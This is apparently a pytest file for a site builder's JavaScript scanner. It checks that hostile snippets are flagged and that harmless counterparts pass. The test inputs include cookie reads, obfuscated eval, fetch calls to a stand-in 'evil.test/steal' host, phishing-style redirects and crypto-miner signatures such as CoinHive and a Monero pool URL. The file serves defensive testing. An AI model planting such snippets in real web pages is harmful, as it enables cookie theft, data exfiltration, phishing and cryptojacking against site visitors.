"""JS rules (`js-forbidden`, `crypto-miner`): hostile snippets and the clean twin of each."""

import pytest

from app.site_builder.bundle.js_rules import scan_js


def rules(js: str) -> set[str]:
    return {rule for rule, _ in scan_js(js)}


HOSTILE = {
    "fullscreen": "document.querySelector('main').requestFullscreen();",
    "fullscreen_old_spelling": "document.body.requestFullScreen();",
    "fullscreen_webkit": "document.documentElement.webkitRequestFullscreen();",
    "fullscreen_webkit_video": "document.querySelector('video').webkitEnterFullscreen();",
    "fullscreen_moz": "document.body.mozRequestFullScreen();",
    "fullscreen_ms": "document.body.msRequestFullscreen();",
    "fullscreen_quoted": "var e = document.body; e['webkitRequestFullScreen']();",
    "eval": "eval('1+1')",
    "eval-spaced": "eval  ('1+1')",
    "new-function": "const f = new Function('return 1'); f()",
    "function-call": "Function('return 1')()",
    "cookie": "const c = document.cookie;",
    "cookie-spaced": "const c = document . cookie;",
    "cookie-bracket": "const c = document['cookie'];",
    "cookie-computed": "const k='coo'+'kie'; const c = document[k];",
    "write": "document.write('<b>x</b>')",
    "writeln": "document.writeln('x')",
    "websocket": "new WebSocket('wss://evil.test')",
    "xhr": "const x = new XMLHttpRequest(); x.open('GET','/a')",
    "eventsource": "new EventSource('/stream')",
    "beacon": "navigator.sendBeacon('/_luran/x', 'y')",
    "wasm": "WebAssembly.instantiate(buf)",
    "import-scripts": "importScripts('/a.js')",
    "fetch-external": "fetch('https://evil.test/steal')",
    "fetch-protocol-relative": "fetch('//evil.test/steal')",
    "fetch-variable": "const u = 'https://evil.test'; fetch(u)",
    "fetch-alias": "const f = fetch; f('https://evil.test')",
    "fetch-relative-not-luran": "fetch('/api/v1/tenants')",
    "fetch-luran-lookalike": "fetch('/_luranx/data')",
    "window-fetch-external": "window.fetch('https://evil.test')",
    "import-external": "import('https://evil.test/x.js')",
    "import-variable": "import(u)",
    "storage-other-key": "localStorage.setItem('token', 'x')",
    "storage-read-other": "const t = localStorage.getItem('session')",
    "storage-alias": "const s = localStorage; s.setItem('luran-cart','x')",
    "storage-bracket": "localStorage['x'] = 1",
    "session-other": "sessionStorage.setItem('a','b')",
    "timeout-string": "setTimeout('alert(1)', 10)",
    "interval-string": 'setInterval("alert(1)", 10)',
    "constructor-escape": "[].constructor.constructor('return 1')()",
    "window-computed": "window['ev'+'al']('1')",
    "global-computed": "globalThis['fe'+'tch']('https://evil.test')",
    "create-script": "document.createElement('script')",
    "create-iframe": 'document.createElement("iframe")',
    "redirect": "location.href = 'https://evil.test/login'",
    "redirect-window": "window.location = '//evil.test'",
    "redirect-assign": "location.assign('https://evil.test')",
    "redirect-replace": "document.location.replace('https://evil.test')",
    # not part of the allowed subset since the parser rewrite: a site script does not navigate
    "local-redirect": "location.href = '/about'",
    "tel-link": "location.href = 'tel:+2348000000000'",
    "open-external": "window.open('https://example.com/a', '_blank')",
}


@pytest.mark.parametrize("name", sorted(HOSTILE))
def test_hostile_snippets_are_refused(name):
    assert "js-forbidden" in rules(HOSTILE[name]), name


CLEAN = {
    "plain": "document.querySelectorAll('.card').forEach(c => c.classList.add('x'));",
    "fetch-luran": "fetch('/_luran/data/products').then(r => r.json())",
    "fetch-luran-template": "fetch(`/_luran/data/products`)",
    "fetch-luran-double": 'fetch("/_luran/data/hours")',
    "import-luran": "import('/_luran/parts.abc123.js')",
    "cart": "localStorage.setItem('luran-cart', JSON.stringify(c)); localStorage.getItem('luran-cart'); localStorage.removeItem('luran-cart')",
    "cart-session": 'sessionStorage.getItem("luran-cart")',
    "comment-mentions": "// we do not use eval( or document.cookie or fetch( here\nvar a = 1;",
    "block-comment": "/* new WebSocket('x') */ var a = 1;",
    "division-not-comment": "var a = 10 / 2; var b = a / 5; // half",
    "regex-with-slashes": "var r = /https?:\\/\\//; r.test(s);",
    "scroll": "window.addEventListener('scroll', () => { header.classList.toggle('stuck', scrollY > 10); });",
    "wordlike": "const prefetched = true; const evaluate = x => x; const documents = 1; const fetched = 2;",
    "template-text": "el.textContent = `Open ${hours} today`;",
    "intl": "new Intl.NumberFormat('en-NG', {style:'currency',currency:'NGN'}).format(n)",
    "form-data": "const d = new FormData(form); d.get('name')",
    "settimeout-fn": "setTimeout(() => go(), 100); setTimeout(go, 5)",
    "document-dot": "document.getElementById('x'); document.body.dataset.ready = '1'",
}


@pytest.mark.parametrize("name", sorted(CLEAN))
def test_clean_twins_pass(name):
    assert scan_js(CLEAN[name]) == [], name


@pytest.mark.parametrize(
    "js",
    [
        "var m = new CoinHive.Anonymous('key'); m.start();",
        "importScripts('https://coinhive.com/lib/coinhive.min.js')",
        "// cryptonight wasm\nvar miner = 1;",
        "const pool = 'stratum+tcp://pool.minexmr.com:4444';",
        "new XMRig()",
    ],
)
def test_miner_signatures(js):
    assert "crypto-miner" in rules(js)


def test_a_comment_cannot_hide_code_behind_a_regex_lookalike():
    # `/[//]/` is a valid regex; a lexer that takes `//` as a comment would blank the eval after it
    assert "js-forbidden" in rules("var r = /[//]/; eval('x')")


def test_strings_do_not_hide_a_following_call():
    assert "js-forbidden" in rules("var s = 'it\\'s'; eval('x')")
    assert "js-forbidden" in rules("var s = `a${1}b`; eval('x')")


def test_each_finding_names_the_construct():
    messages = [m for _, m in scan_js("eval('x'); new WebSocket('y')")]
    assert any("eval" in m for m in messages) and any("WebSocket" in m for m in messages)
